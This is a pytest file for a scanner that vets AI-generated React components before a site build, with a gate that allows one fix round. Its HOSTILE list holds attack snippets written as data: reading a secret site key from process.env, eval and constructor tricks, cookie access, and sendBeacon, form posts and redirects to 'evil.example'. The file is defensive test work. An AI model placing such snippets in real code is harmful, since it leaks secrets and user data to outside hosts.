"""The hard safety scan of model-written code (D-401, Plan A Phase 1): hostile snippets are refused, normal parts pass,
an unsafe part gets one fix round and then falls back, and model parts load only in the browser. No model calls."""
import re
import shutil
from pathlib import Path

import pytest

from agents.build_worker import TEMPLATE
from agents.frontend_generator import code_scan, gate
from agents.frontend_generator.code_scan import DEFAULT_EMBEDS, scan_model_code
from agents.frontend_generator.compiler import client_wrapper
from agents.frontend_generator.custom_writer import Part
from agents.frontend_generator.postprocess import postprocess
from agents.gateway import CallUsage
from agents.build_worker import BuildResult, Issue, Step

pytestmark = pytest.mark.skipif(not shutil.which("node") or not (TEMPLATE / "node_modules" / "typescript").exists(),
                                reason="needs Node and site_template/node_modules")

FOLDER = "components/custom/bmi/"
HOSTILE = [
    'import fs from "fs"',
    'import { readFileSync } from "node:fs"',
    'import * as cp from "child_process"',
    'import axios from "axios"',
    'import { forge } from "@/lib/forge"',
    'export * from "../../lib/forge"',
    'import x from "./../other/x"',
    'import type { Secret } from "@/lib/forge"\nexport const a: Secret | null = null',
    'const fs = require("fs")',
    'const m = await import("fs")',
    'const k = process.env.FORGE_SITE_KEY',
    'const k = process["env"]["FORGE_SITE_KEY"]',
    'const k = process /* hidden */ .env',
    'globalThis.fetch("/api/data/orders")',
    'fetch("/api/data/orders")',
    'const go = fetch; go("x")',
    'const r = new XMLHttpRequest()',
    'const s = new WebSocket("wss://x")',
    'const e = new EventSource("/x")',
    'eval("alert(1)")',
    'const f = new Function("return 1")',
    '[].constructor.constructor("alert(1)")()',
    'const o = {}; o.__proto__.x = 1',
    'document.cookie = "a=b"',
    'const c = document["cookie"]',
    'const w = window; w["fe" + "tch"]("/x")',
    'window["fetch"]("/x")',
    'self["eval"]("1")',
    'window.fetch("/api/data/orders")',
    'const n = window.process',
    'useEffect(() => { window.location.href = "https://evil.example" }, [])',
    'location.assign("https://evil.example")',
    'window.location = "https://evil.example" as any',
    'setTimeout("alert(1)", 10)',
    'navigator.sendBeacon("https://evil.example", "x")',
    'const w = new Worker("/w.js")',
    'export function A() { return <div dangerouslySetInnerHTML={{ __html: "<b>x</b>" }} /> }',
    'export function A() { return <script>{"alert(1)"}</script> }',
    'export function A() { return <iframe src="https://evil.example/x" title="x" /> }',
    'export function A({ url }: { url: string }) { return <iframe src={url} title="x" /> }',
    'export function A() { return <a href="javascript:alert(1)">x</a> }',
    'export function A() { return <form action="https://evil.example/collect"><button>Go</button></form> }',
    'export function A() { return <object data="x.swf" /> }',
    'export function A() { return <link rel="stylesheet" href="https://evil.example/x.css" /> }',
]

NORMAL = [
    # a calculator with state and events
    '''"use client"
import { useState } from "react"
import { Calculator } from "lucide-react"
import { Button } from "@/components/ui/button"
import { Input } from "@/components/ui/input"
export interface BmiProps { title?: string }
export function Bmi({ title = "Check your BMI" }: BmiProps) {
  const [w, setW] = useState(70)
  const [h, setH] = useState(1.75)
  return (
    <section className="py-16"><div className="mx-auto max-w-6xl px-6">
      <h2 className="text-2xl font-semibold"><Calculator className="inline" /> {title}</h2>
      <Input type="number" value={w} onChange={(e) => setW(Number(e.target.value))} aria-label="Weight" />
      <Input type="number" value={h} onChange={(e) => setH(Number(e.target.value))} aria-label="Height" />
      <Button type="button" onClick={() => setW(w)}>Work it out</Button>
      <p>{(w / (h * h)).toFixed(1)}</p>
    </div></section>
  )
}''',
    # a countdown with an effect and an interval
    '''"use client"
import { useEffect, useState } from "react"
export function Countdown({ to = "2027-01-01" }: { to?: string }) {
  const [now, setNow] = useState(Date.now())
  useEffect(() => { const id = setInterval(() => setNow(Date.now()), 1000); return () => clearInterval(id) }, [])
  const left = Math.max(0, new Date(to).getTime() - now)
  return <section className="py-16"><h2>Launch in {Math.floor(left / 86400000)} days</h2></section>
}''',
    # words that look dangerous in text, comments and strings only
    '''// we never fetch() or eval() here; process.env is not read
export function About() {
  const note = "Our process: we fetch fresh fruit, document every order and eval each recipe."
  return <section className="py-16"><h2>Our process</h2><p>{note}</p><p>We don't use window cleaner or cookies.</p></section>
}''',
    # window and document used only as window.x / document.x, typeof window
    '''"use client"
import { useEffect, useState } from "react"
export function BackUp() {
  const [y, setY] = useState(0)
  useEffect(() => {
    if (typeof window === "undefined") return
    const on = () => setY(window.scrollY)
    window.addEventListener("scroll", on)
    document.title = document.title || "Site"
    return () => window.removeEventListener("scroll", on)
  }, [])
  return <button type="button" onClick={() => window.scrollTo({ top: 0 })}>Top ({y})</button>
}''',
    # links, an image and next/link
    '''import Link from "next/link"
import Image from "next/image"
export function Branches({ items = [] as { name: string; map: string }[] }) {
  return <section className="py-16"><ul>{items.map((b) => <li key={b.name}><Link href="/contact">{b.name}</Link>
    <a href={b.map} target="_blank" rel="noreferrer">Directions</a></li>)}</ul>
    <Image src="/uploads/x.webp" alt="Shop front" width={400} height={300} /></section>
}''',
    # embeds: a fixed YouTube URL and safeEmbed for the owner's own link
    '''import { safeEmbed, cn } from "@/lib/utils"
export function Tour({ url = "" }: { url?: string }) {
  return <section className={cn("py-16")}><iframe src="https://www.youtube.com/embed/abc123" title="Video" />
    <iframe src={safeEmbed(url)} title="Tour" /></section>
}''',
    # a quiz with a form handled on submit, local storage
    '''"use client"
import { useState, type FormEvent } from "react"
export function Quiz() {
  const [answer, setAnswer] = useState("")
  const [done, setDone] = useState(false)
  const submit = (e: FormEvent) => { e.preventDefault(); localStorage.setItem("quiz", answer); setDone(true) }
  return <form onSubmit={submit}><label>Budget<input value={answer} onChange={(e) => setAnswer(e.target.value)} /></label>
    <button type="submit">See my package</button>{done && <p>Thanks!</p>}</form>
}''',
    # a helper file in the part's own folder, imported two ways
    '''import { score } from "./score"
import { label } from "@/components/custom/bmi/label"
export function Fit({ n = 3 }: { n?: number }) { return <section className="py-16"><h2>{label(score(n))}</h2></section> }''',
    # types with Function, object keys named like banned globals, destructuring
    '''type Handler = Function
interface Row { process: string; fetch: boolean }
export function Steps({ rows = [] as Row[], onPick }: { rows?: Row[]; onPick?: Handler }) {
  const view = rows.map(({ process: step }) => step)
  const settings = { eval: false, process: "manual" }
  return <section className="py-16"><ol>{view.map((s) => <li key={s}>{s}</li>)}</ol><p>{settings.process}</p></section>
}''',
    # a fee estimator with a native select and maths
    '''"use client"
import { useMemo, useState } from "react"
import { Label } from "@/components/ui/label"
const FEES: Record<string, number> = { family: 30000, property: 50000, corporate: 120000 }
export function FeeEstimator() {
  const [kind, setKind] = useState("family")
  const fee = useMemo(() => FEES[kind] ?? 0, [kind])
  return <section className="py-16"><h2>Rough fee</h2><Label htmlFor="kind">Type of case</Label>
    <select id="kind" value={kind} onChange={(e) => setKind(e.target.value)}>
      {Object.keys(FEES).map((k) => <option key={k} value={k}>{k}</option>)}</select>
    <p>From {fee.toLocaleString()}</p></section>
}''',
]


def test_the_table_is_big_enough():
    assert len(HOSTILE) >= 25 and len(NORMAL) >= 10


@pytest.mark.parametrize("snippet", HOSTILE)
def test_hostile_code_is_refused(snippet):
    assert scan_model_code(snippet, FOLDER + "bmi.tsx", FOLDER), snippet


@pytest.mark.parametrize("source", NORMAL, ids=[f"normal-{i}" for i in range(len(NORMAL))])
def test_normal_parts_pass(source):
    assert scan_model_code(source, FOLDER + "bmi.tsx", FOLDER) == []


def test_a_library_file_may_keep_its_own_imports():
    code = 'import { useCart } from "@/lib/cart"\nexport function A() { return <p>{String(useCart())}</p> }\n'
    assert scan_model_code(code, FOLDER + "a.tsx", FOLDER)
    assert scan_model_code(code, FOLDER + "a.tsx", FOLDER, frozenset({"@/lib/cart"})) == []


def test_the_embed_list_matches_the_site_template():
    utils = (TEMPLATE / "lib" / "utils.ts").read_text(encoding="utf-8")
    block = utils[utils.index("EMBED_PREFIXES = ["):utils.index("]", utils.index("EMBED_PREFIXES = ["))]
    assert tuple(re.findall(r'"([^"]+)"', block)) == DEFAULT_EMBEDS


def test_every_model_file_is_made_browser_only():
    out, _, _ = postprocess({FOLDER + "bmi.tsx": "export function Bmi() { return null }\n",
                             FOLDER + "score.ts": '"use client"\nexport const score = (n: number) => n\n'}, FOLDER)
    assert all(text.startswith('"use client"') for text in out.values())
    assert out[FOLDER + "score.ts"].count('"use client"') == 1
    wrapper = client_wrapper("Bmi", "@/components/custom/bmi/bmi")
    assert wrapper.startswith('"use client"') and "ssr: false" in wrapper and 'import("@/components/custom/bmi/bmi")' in wrapper


# ---------------------------------------------------------------- the gate: one fix round, then the fallback
PART = Part("home.bmi", "custom", "BMI calculator", FOLDER + "bmi.tsx", "Bmi", "export interface BmiProps {}")
FS = 'import fs from "fs"\nexport function Bmi() { return <section>{String(fs)}</section> }\n'
SAFE = 'export function Bmi() { return <section className="py-16"><h2>BMI</h2></section> }\n'


def _gate(monkeypatch, code, replies):
    sent = iter(replies)
    calls = []

    def fake_call(*a, **k):
        calls.append(a)
        return {PART.file: next(sent)}, CallUsage()
    monkeypatch.setattr(gate, "call_files", fake_call)

    def build(files, build_id=None):                  # fails while the part holds the typo 'stmps'
        ok = "stmps" not in files.get(PART.file, "")
        issues = [] if ok else [Issue(PART.file, 1, 1, "Cannot find name 'stmps'.", "TS2304")]
        return BuildResult(ok, [Step("typecheck", ok, 1.0, issues)] + ([Step("build", True, 1.0)] if ok else []), 1.0)
    lines = []
    res = gate.run_gate(lambda written: {"app/page.tsx": "export default function P() { return null }"},
                        {PART.section_id: PART}, {PART.section_id: {PART.file: code}}, 1.0, lines.append, build=build)
    return res, calls, lines


def test_a_part_that_imports_fs_ends_as_its_fallback_with_a_clear_line(monkeypatch):
    res, calls, lines = _gate(monkeypatch, FS, [FS])               # the fix keeps the import
    assert len(calls) == 1 and res.safety_rounds == 1               # exactly one fix round
    assert PART.section_id not in res.written and PART.file not in res.files
    assert res.ok and res.fallbacks and "import from 'fs' is not allowed" in res.fallbacks[0][1]
    assert any("Replaced BMI calculator with a plain section" in line and "unsafe code" in line for line in lines)


def test_an_unsafe_part_whose_fix_is_safe_is_kept(monkeypatch):
    res, calls, _ = _gate(monkeypatch, FS, [SAFE])
    assert len(calls) == 1 and res.ok and PART.section_id in res.written
    assert "fs" not in res.files[PART.file] and res.files[PART.file].startswith('"use client"')


def test_a_later_fix_that_adds_unsafe_code_is_thrown_away(monkeypatch):
    broken = 'export function Bmi() { return <section className="py-16">{stmps}</section> }\n'
    sneaky = 'export function Bmi() { const k = process.env.FORGE_SITE_KEY; return <section>{k}</section> }\n'
    res, _, lines = _gate(monkeypatch, broken, [sneaky, SAFE])
    assert any("has unsafe code" in line for line in lines)
    assert res.ok and "process" not in res.files.get(PART.file, "")


def test_without_node_no_model_code_is_used(monkeypatch):
    def missing(*a, **k):
        raise code_scan.ScanUnavailable("no node")
    monkeypatch.setattr(code_scan, "scan_files", missing)
    res, calls, _ = _gate(monkeypatch, SAFE, [])
    assert not calls and PART.section_id not in res.written and "could not be checked" in res.fallbacks[0][1]
